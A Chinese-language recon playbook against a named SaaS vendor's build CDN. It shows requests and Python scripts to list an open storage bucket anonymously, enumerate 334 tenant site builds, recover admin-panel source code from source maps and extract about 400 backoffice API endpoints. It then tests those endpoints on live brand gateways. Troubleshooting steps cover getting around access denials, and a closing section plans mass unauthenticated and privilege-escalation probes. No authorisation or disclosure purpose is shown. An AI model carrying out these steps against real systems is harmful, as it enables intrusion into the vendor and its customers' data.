# VirtualSoft 构建 CDN：匿名 GCS 桶列举 + 三套管理端 sourcemap → 后台 API 契约

## 0. 前置条件
- 目标：`https://code-compiled.virtualsoft.tech`（VirtualSoft 白标 SaaS 的源码构建 CDN，host 直挂 GCS 桶）
- 零凭据：无 Cookie / 无 Authorization / 无 x-token / 无签名，全程只读 GET
- 出网：普通 HTTPS 出口 + 常规浏览器 UA；本机有系统代理时 `--noproxy '*'` 直连（代理会改写 XML/体积）
- 关联产品面：`backofficeapi.<brand>.com/BonusApi/`、`backofficeapi.<brand>.com/ApiMkt/`（VirtualSoft 后台网关）

## 1. 主判据：桶根级前缀匿名可列
```http
GET /?delimiter=/ HTTP/2
Host: code-compiled.virtualsoft.tech
User-Agent: <ARTEX_UA>
```
```http
HTTP/2 200
content-type: application/xml

<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name>code-compiled.virtualsoft.tech</Name>
  <Prefix></Prefix>
  <Prefix>backoffice/</Prefix>
  <Prefix>bonus/</Prefix>
  <Prefix>marketing/</Prefix>
  <Prefix>sitebuilder/</Prefix>
  <Prefix>sites-online/</Prefix>
  <Prefix>stage/</Prefix>
  <IsTruncated>false</IsTruncated>
</ListBucketResult>
```
六个业务前缀 = 后台 / 奖金 / 营销 / 建站器 / 站点 / 预发布 构建全在同一个桶里。其中 `stage/` 下再分 `stage/backoffice/`（生产/预发后台 Webix 构建）与 `stage/<站点>/`。
阴性对照：随机 key（如 `/zzz-not-exist/`）应返回 404 `NoSuchKey`，用以排除 catch-all 前端。

## 2. 全量站点构建目录（334 个）
```http
GET /?prefix=sites-online/&delimiter=/ HTTP/2
Host: code-compiled.virtualsoft.tech
```
```xml
HTTP/2 200
<ListBucketResult ...>
  <Name>code-compiled.virtualsoft.tech</Name>
  <Prefix>sites-online/</Prefix>
  <Prefix>sites-online/ass_1739030431471054617/</Prefix>
  ...
  <IsTruncated>true</IsTruncated>
  <NextMarker>sites-online/ass_xxxxxxxxxxxxxxx/</NextMarker>
</ListBucketResult>
```
分页脚本（NextMarker → 下一次 `&marker=`，直到 `IsTruncated=false`）：
```python
import urllib.request, xml.etree.ElementTree as ET
H='https://code-compiled.virtualsoft.tech/'
marker=''; dirs=set()
while True:
    u=f'{H}?prefix=sites-online/&delimiter=/' + (f'&marker={marker}' if marker else '')
    b=urllib.request.urlopen(u, timeout=30).read()
    r=ET.fromstring(b); ns={'s':'http://doc.s3.amazonaws.com/2006-03-01'}
    dirs |= {p.text for p in r.findall('.//s:CommonPrefixes/s:Prefix', ns)}
    if r.findtext('s:IsTruncated', 'false', ns) != 'true': break
    marker = r.findtext('s:NextMarker')
    if not marker: break
print(len(dirs))   # 实测 334
```
目录名 `ass_<16 位微秒时间戳>/` 对应各白标站点的构建批次——可枚举平台下全部租户站点（资产测绘价值）。

## 3. stage/backoffice/：生产后台 Webix 全量 bundle（新面）
`stage/backoffice/` 前缀本身无子目录，对象直接平铺，实测该前缀 **6,261 个键**。
```http
GET /?prefix=stage/backoffice/&delimiter=/ HTTP/2
Host: code-compiled.virtualsoft.tech
```
```xml
HTTP/2 200
content-type: application/xml
<ListBucketResult ...>
  <Name>code-compiled.virtualsoft.tech</Name>
  <Prefix>stage/backoffice/</Prefix>
  ...
  <Key>stage/backoffice/myapp.js</Key>
  ...
  <Key>stage/backoffice/myapp.js.map</Key>
  ...
</ListBucketResult>
```
```http
HEAD /stage/backoffice/myapp.js HTTP/2
Host: code-compiled.virtualsoft.tech
→ HTTP/2 200, content-length: 7996962

HEAD /stage/backoffice/myapp.js.map HTTP/2
Host: code-compiled.virtualsoft.tech
→ HTTP/2 200, content-length: 2327272
```
`myapp.js` 是 Webix 后台单文件 bundle，压缩态，但 Controller/Method 契约以字面量形式保留：
- 基址常量 `https://backofficeapi.virtualsoft.tech/`
- 请求 URL 由 `geturlApi()` 拼接，调用点形如 `geturlApi()+'Accounting/SaveExpenses'`
- 正则 `['"]([A-Z][A-Za-z]+/[A-Z][A-Za-z]+)['"]` 实测抽出 **395 条 Controller/Method**，其中写类（Save/Add/Edit/Delete/Update/Set/Insert/Remove）**166 条**
- 分布示例：Accounting 78 / Client 55 / UserManagement 22 / …（其余为 Games、Reports、Promotions 等）

抽契约：
```python
import re
b = open('myapp.js', encoding='utf-8', errors='ignore').read()
c = sorted(set(re.findall(r"['\"]([A-Z][A-Za-z]+/[A-Z][A-Za-z]+)['\"]", b)))
print(len(c))                                   # 395
w = [x for x in c if re.search(r'/(Save|Add|Edit|Delete|Update|Set|Insert|Remove)', x)]
print(len(w))                                   # 166
print(sorted(set(re.findall(r'https://[a-z0-9.\-]+/', b))))   # 基址
```
这 395 条即后台完整 API 契约，可用于逐个做未鉴权/越权探针（参考类、字典类、报表类优先）。

## 4. marketing/：Angular map 带 sourcesContent（直接给源码）
```http
GET /marketing/assets-/main-es2015.js.map HTTP/2
Host: code-compiled.virtualsoft.tech
```
```http
HTTP/2 200
content-length: 2917286
```
```json
{"version":3,
 "sources":[ ... 82 项 ... ],
 "sourcesContent":[ ... 82 份完整 TS/HTML 源码 ... ]}
```
`environment` 段实测：
- `API_URL: 'https://backofficeapi.virtualsoft.tech/ApiMkt/'`
- `url2: 'https://apidev.virtualsoft.tech/apipv/ApiMkt/'`（备用/开发基址，另记一处 admincert 备用基址）
- 源码内 `ApiMkt` 命名空间共 **42 个接口**（营销活动、券、客户分层、报表等）

`marketing/` 下同样有 `assets-<id>/` 散列目录；`assets-/`（无 id）也常常直接可读——先列举再决定用哪个。

## 5. bonus/：Bonus/Loyalty 管理端 map → BonusApi 契约
```http
GET /?prefix=bonus/&delimiter=/ HTTP/2       → 200，90 个 assets-<id>/
GET /bonus/assets-1774462189509733790/main.js.map HTTP/2
```
```http
HTTP/2 200
content-type: application/octet-stream
content-length: 8140491
```
```json
{"version":3,
 "sources":["webpack:///./src/app/app.component.ts","webpack:///./src/app/bonus/bonus.component.ts", ... 共 123 条],
 "sourcesContent":["...全量 TypeScript/HTML 源码内联..."]}
```
另有 `/bonus/assets-/main.js.map`（6,054,571 B）同样可读——部分目录连 id 都不用猜。
还原产出：
- `src/environments/environment.ts`：`API_URL: 'https://backofficeapi.virtualsoft.tech/BonusApi/'`、`API_URL_2: 'https://backofficeapi.virtualsoft.tech/'`
- `src/betokenjs/betoken-obj.js`：axios 请求头 `x-token` 取自 `localStorage['x-token']`
- 静态提取 57 个 BonusApi 端点，如 `Bonus/GetBonusDefinitions`、`Bonus/GetBonusTypes`、`Users/GetUsersProperty`、`Client/GetRegions`、`Reference/GetCurrencies`、`Games/GetCategories`、`Lottery/*`、`Jackpot/*`

## 6. 契约在品牌网关上的落地验证
```http
POST /BonusApi/Reference/GetCurrencies HTTP/2
Host: backofficeapi.<brand>.com
Content-Type: application/json
Origin: https://<brand>.com
Referer: https://<brand>.com/

{}
```
```http
HTTP/2 200
{"HasError":false,"AlertType":"success","AlertMessage":"","ModelErrors":[],
 "Data":[{"Id":"COP","Name":"COP"},{"Id":"USD","Name":"USD"}, ...]}
```
参考类接口无 x-token 即可用 → 泄露的接口清单可直接驱动目标。
受门禁端点对照（`Bonus/GetBonusTypes`、`Client/GetRegions`、`Games/GetCategories`、`Users/GetUsersProperty` 等 15 个）：
```http
HTTP/2 200
{"HasError":true,"AlertType":"danger","AlertMessage":"f","CodeError":20000,"SS":"<内网IP>"}
```
`CodeError:20000` = 会话门禁生效；`SS` 回显内网会话服务器 IP。这就是本泄露的影响上限边界：拿到的是接口面与前端逻辑，不是会话。

## 7. 判定表
| 观察 | 结论 |
|---|---|
| `/?delimiter=/` → 200 XML + 业务前缀 | 桶 list 匿名开放，成立 |
| `/?prefix=stage/backoffice/&delimiter=/` → 200 + `<Key>stage/backoffice/myapp.js` | 生产后台构建对象可列 |
| `myapp.js` → 200 且体积 ~8MB | Webix 后台 bundle 泄露成立 |
| `main-es2015.js.map` / `main.js.map` → 200 + `sourcesContent` | 源码泄露成立 |
| `myapp.js` / `*.map` → 403/404 | 本前缀结论不成立（已轮换或收紧） |
| BonusApi 参考端点 200 `HasError:false` | 契约真实可用 |
| 业务端点 200 `CodeError:20000` + `SS` | 门禁生效，影响止于信息面 |

## 8. 失败排查
1. `AccessDenied` / `403` → 桶 ACL 收紧或 CDN 前置 WAF；换常规浏览器 UA、直连、重试不同前缀。
2. `404 NoSuchKey` → `assets-<id>` 随发版轮换，回到列举步骤重新拿，别复用旧 id。
3. 只拿到 minified bundle → 必须取同名 `.js.map`，压缩体里没有 `sourcesContent`；Webix 的 `myapp.js` 例外（无源码，全靠正则抽字面量）。
4. `?delimiter=/` 返回 HTML → 命中落地页/catch-all，用随机 key 做阴性对照排除。
5. 打网关出现 `500/502` → 检查是否经 mitm 代理、是否缺 `Origin/Referer`（部分品牌网关按来源校验）。

## 9. 延伸利用方向
- 用 334 个站点构建目录做全租户资产测绘（各白标品牌域、构建批次时间线）。
- 用 Webix 395 条 Controller/Method 契约（重点 166 条写类）做批量未鉴权/越权探针，写类只做一次幂等调用即停。
- 用营销端 82 份 TS/HTML 源码还原路由、权限判断与 ApiMkt 42 接口，优先打只读字典/报表类。
- 对照 `apidev` / `admincert` 备用基址，检查同一契约在预发环境是否门禁更松。